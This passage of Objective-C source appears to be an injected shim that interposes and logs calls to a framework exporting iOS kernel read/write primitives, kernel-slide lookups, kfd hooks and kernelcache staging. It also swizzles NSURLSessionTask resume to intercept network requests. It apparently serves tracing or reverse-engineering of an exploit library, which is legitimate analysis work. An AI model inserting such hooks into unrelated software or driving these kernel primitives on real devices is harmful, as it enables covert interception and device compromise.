}
REF_INTERPOSE(trx_w_ds_is_ready, ds_is_ready)
extern void ds_isvalid(void);
static uintptr_t trx_w_ds_isvalid(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_isvalid");
    RSLog(@"call ds_isvalid(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_isvalid=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_isvalid, ds_isvalid)
extern void ds_kallocarrdec(void);
static uintptr_t trx_w_ds_kallocarrdec(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kallocarrdec");
    RSLog(@"call ds_kallocarrdec(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kallocarrdec=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kallocarrdec, ds_kallocarrdec)
extern void ds_khexdump(void);
static uintptr_t trx_w_ds_khexdump(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_khexdump");
    RSLog(@"call ds_khexdump(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_khexdump=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_khexdump, ds_khexdump)
extern void ds_kread(void);
static uintptr_t trx_w_ds_kread(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kread");
    RSLog(@"call ds_kread(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kread=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kread, ds_kread)
extern void ds_kread16(void);
static uintptr_t trx_w_ds_kread16(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kread16");
    RSLog(@"call ds_kread16(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kread16=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kread16, ds_kread16)
extern void ds_kread32(void);
static uintptr_t trx_w_ds_kread32(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kread32");
    RSLog(@"call ds_kread32(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kread32=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kread32, ds_kread32)
extern void ds_kread64(void);
static uintptr_t trx_w_ds_kread64(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kread64");
    RSLog(@"call ds_kread64(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kread64=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kread64, ds_kread64)
extern void ds_kread8(void);
static uintptr_t trx_w_ds_kread8(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kread8");
    RSLog(@"call ds_kread8(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kread8=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kread8, ds_kread8)
extern void ds_kreadbuf(void);
static uintptr_t trx_w_ds_kreadbuf(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kreadbuf");
    RSLog(@"call ds_kreadbuf(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kreadbuf=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kreadbuf, ds_kreadbuf)
extern void ds_kreadptr(void);
static uintptr_t trx_w_ds_kreadptr(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kreadptr");
    RSLog(@"call ds_kreadptr(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kreadptr=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kreadptr, ds_kreadptr)
extern void ds_kreadsmrptr(void);
static uintptr_t trx_w_ds_kreadsmrptr(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kreadsmrptr");
    RSLog(@"call ds_kreadsmrptr(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kreadsmrptr=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kreadsmrptr, ds_kreadsmrptr)
extern void ds_kwrite(void);
static uintptr_t trx_w_ds_kwrite(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kwrite");
    RSLog(@"call ds_kwrite(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kwrite=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kwrite, ds_kwrite)
extern void ds_kwrite16(void);
static uintptr_t trx_w_ds_kwrite16(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kwrite16");
    RSLog(@"call ds_kwrite16(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kwrite16=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kwrite16, ds_kwrite16)
extern void ds_kwrite32(void);
static uintptr_t trx_w_ds_kwrite32(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kwrite32");
    RSLog(@"call ds_kwrite32(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kwrite32=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kwrite32, ds_kwrite32)
extern void ds_kwrite64(void);
static uintptr_t trx_w_ds_kwrite64(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kwrite64");
    RSLog(@"call ds_kwrite64(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kwrite64=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kwrite64, ds_kwrite64)
extern void ds_kwrite8(void);
static uintptr_t trx_w_ds_kwrite8(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kwrite8");
    RSLog(@"call ds_kwrite8(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kwrite8=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kwrite8, ds_kwrite8)
extern void ds_kwritebuf(void);
static uintptr_t trx_w_ds_kwritebuf(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kwritebuf");
    RSLog(@"call ds_kwritebuf(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kwritebuf=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kwritebuf, ds_kwritebuf)
extern void ds_kwritezoneelement(void);
static uintptr_t trx_w_ds_kwritezoneelement(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_kwritezoneelement");
    RSLog(@"call ds_kwritezoneelement(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_kwritezoneelement=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_kwritezoneelement, ds_kwritezoneelement)
extern void ds_legacy1516_active(void);
static uintptr_t trx_w_ds_legacy1516_active(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_active");
    RSLog(@"call ds_legacy1516_active(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_active=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_active, ds_legacy1516_active)
extern void ds_legacy1516_diag_step(void);
static uintptr_t trx_w_ds_legacy1516_diag_step(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_diag_step");
    RSLog(@"call ds_legacy1516_diag_step(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_diag_step=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_diag_step, ds_legacy1516_diag_step)
extern void ds_legacy1516_is_target_os(void);
static uintptr_t trx_w_ds_legacy1516_is_target_os(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_is_target_os");
    RSLog(@"call ds_legacy1516_is_target_os(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_is_target_os=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_is_target_os, ds_legacy1516_is_target_os)
extern void ds_legacy1516_kernel_base(void);
static uintptr_t trx_w_ds_legacy1516_kernel_base(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kernel_base");
    RSLog(@"call ds_legacy1516_kernel_base(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kernel_base=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kernel_base, ds_legacy1516_kernel_base)
extern void ds_legacy1516_kernel_slide(void);
static uintptr_t trx_w_ds_legacy1516_kernel_slide(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kernel_slide");
    RSLog(@"call ds_legacy1516_kernel_slide(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kernel_slide=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kernel_slide, ds_legacy1516_kernel_slide)
extern void ds_legacy1516_kfd_busy(void);
static uintptr_t trx_w_ds_legacy1516_kfd_busy(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kfd_busy");
    RSLog(@"call ds_legacy1516_kfd_busy(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kfd_busy=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kfd_busy, ds_legacy1516_kfd_busy)
extern void ds_legacy1516_kread(void);
static uintptr_t trx_w_ds_legacy1516_kread(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kread");
    RSLog(@"call ds_legacy1516_kread(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kread=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kread, ds_legacy1516_kread)
extern void ds_legacy1516_kread16(void);
static uintptr_t trx_w_ds_legacy1516_kread16(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kread16");
    RSLog(@"call ds_legacy1516_kread16(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kread16=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kread16, ds_legacy1516_kread16)
extern void ds_legacy1516_kread32(void);
static uintptr_t trx_w_ds_legacy1516_kread32(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kread32");
    RSLog(@"call ds_legacy1516_kread32(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kread32=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kread32, ds_legacy1516_kread32)
extern void ds_legacy1516_kread64(void);
static uintptr_t trx_w_ds_legacy1516_kread64(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kread64");
    RSLog(@"call ds_legacy1516_kread64(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kread64=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kread64, ds_legacy1516_kread64)
extern void ds_legacy1516_kread8(void);
static uintptr_t trx_w_ds_legacy1516_kread8(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kread8");
    RSLog(@"call ds_legacy1516_kread8(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kread8=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kread8, ds_legacy1516_kread8)
extern void ds_legacy1516_kwrite(void);
static uintptr_t trx_w_ds_legacy1516_kwrite(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kwrite");
    RSLog(@"call ds_legacy1516_kwrite(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kwrite=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kwrite, ds_legacy1516_kwrite)
extern void ds_legacy1516_kwrite16(void);
static uintptr_t trx_w_ds_legacy1516_kwrite16(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kwrite16");
    RSLog(@"call ds_legacy1516_kwrite16(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kwrite16=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kwrite16, ds_legacy1516_kwrite16)
extern void ds_legacy1516_kwrite32(void);
static uintptr_t trx_w_ds_legacy1516_kwrite32(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kwrite32");
    RSLog(@"call ds_legacy1516_kwrite32(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kwrite32=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kwrite32, ds_legacy1516_kwrite32)
extern void ds_legacy1516_kwrite64(void);
static uintptr_t trx_w_ds_legacy1516_kwrite64(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kwrite64");
    RSLog(@"call ds_legacy1516_kwrite64(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kwrite64=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kwrite64, ds_legacy1516_kwrite64)
extern void ds_legacy1516_kwrite8(void);
static uintptr_t trx_w_ds_legacy1516_kwrite8(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_kwrite8");
    RSLog(@"call ds_legacy1516_kwrite8(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_kwrite8=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_kwrite8, ds_legacy1516_kwrite8)
extern void ds_legacy1516_try_stage_kernelcache(void);
static uintptr_t trx_w_ds_legacy1516_try_stage_kernelcache(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_legacy1516_try_stage_kernelcache");
    RSLog(@"call ds_legacy1516_try_stage_kernelcache(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_legacy1516_try_stage_kernelcache=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_legacy1516_try_stage_kernelcache, ds_legacy1516_try_stage_kernelcache)
extern void ds_run_legacy1516(void);
static uintptr_t trx_w_ds_run_legacy1516(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_run_legacy1516");
    RSLog(@"call ds_run_legacy1516(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_run_legacy1516=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_run_legacy1516, ds_run_legacy1516)
extern void ds_set_diag_upload_hook(void);
static uintptr_t trx_w_ds_set_diag_upload_hook(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_set_diag_upload_hook");
    RSLog(@"call ds_set_diag_upload_hook(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_set_diag_upload_hook=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_set_diag_upload_hook, ds_set_diag_upload_hook)
extern void ds_set_log_callback(void);
static uintptr_t trx_w_ds_set_log_callback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_set_log_callback");
    RSLog(@"call ds_set_log_callback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_set_log_callback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_set_log_callback, ds_set_log_callback)
extern void ds_set_post_kfd_hook(void);
static uintptr_t trx_w_ds_set_post_kfd_hook(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_set_post_kfd_hook");
    RSLog(@"call ds_set_post_kfd_hook(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_set_post_kfd_hook=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_set_post_kfd_hook, ds_set_post_kfd_hook)
extern void ds_set_pre_kfd_hook(void);
static uintptr_t trx_w_ds_set_pre_kfd_hook(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_set_pre_kfd_hook");
    RSLog(@"call ds_set_pre_kfd_hook(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_set_pre_kfd_hook=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_set_pre_kfd_hook, ds_set_pre_kfd_hook)
extern void ds_set_progress_callback(void);
static uintptr_t trx_w_ds_set_progress_callback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_set_progress_callback");
    RSLog(@"call ds_set_progress_callback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_set_progress_callback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_set_progress_callback, ds_set_progress_callback)

__attribute__((constructor)) static void REFShimInit(void) {
    Method o = class_getInstanceMethod([NSURLSessionTask class], @selector(resume));
    Method n = class_getInstanceMethod([NSURLSessionTask class], @selector(ref_resume));
    if (o && n) method_exchangeImplementations(o, n);
    NSLog(@"[REFSHIM] loaded (resume hook)");
}
